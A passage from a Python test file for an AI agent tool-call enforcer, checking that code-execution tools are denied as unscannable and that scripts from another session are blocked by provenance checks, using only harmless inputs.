    assert run({"tool": "send_email", "args": {"to": "a@example.com", "body": "hi"}}, rule).outcome == "allow"
    assert run({"tool": "write_file", "args": {"path": "/tmp/a.py", "content": "print(1)"}}, rule).outcome == "allow"


def test_synced_code_execution_passes_capability_and_session(tmp_path):
    """HIGH-1 & LOW-2: evaluate() passes is_code_tool and session_id to scan_code_call."""
    from enforcer.codescan import record_written_file
    from enforcer.registry import ToolRegistry

    reg = ToolRegistry(tmp_path / "reg.json", b"k" * 32)
    names = ("exec_snippet", "run_node", "shell_exec_v2", "run_bash_script", "python_exec")
    reg.sync_from_mcp([{"name": n} for n in names], "2026-12-19T12:00:00+00:00")
    for n in names:
        reg.approve(n, ["code_execution"], "2026-12-19T12:00:01+00:00")

    rule = [act(tool=None, categories=["code_execution"], require="code_scan")]
    for tool, args in (
        ("exec_snippet", {"payload_blob": "import os"}),
        ("run_node", {"js": "console.log(1)"}),
        ("shell_exec_v2", {"command_line": "id"}),
        ("run_bash_script", {"bash_cmd": "whoami"}),
    ):
        dec = evaluate(ToolCall(tool=tool, args=args), rule, SessionState(), DET, NOW, registry=reg)
        assert dec.outcome == "deny" and "code_scan_unscannable_runtime" in dec.reason

    script = tmp_path / "safe.py"
    src = "import math\nprint(math.sqrt(16))\n"
    script.write_text(src, encoding="utf-8")
    rec = record_written_file(str(script), src, "sessA")
    prov = {rec["realpath"]: rec}

    d_cross = evaluate(
        ToolCall(tool="python_exec", args={"path": str(script)}, session_id="sessB"),
        rule, SessionState(), DET, NOW, registry=reg, code_provenance=prov,
    )
    assert d_cross.outcome == "deny" and "code_scan_cross_session_provenance" in d_cross.reason

    d_same = evaluate(
        ToolCall(tool="python_exec", args={"path": str(script)}, session_id="sessA"),
        rule, SessionState(), DET, NOW, registry=reg, code_provenance=prov,
    )
    assert d_same.outcome == "allow"

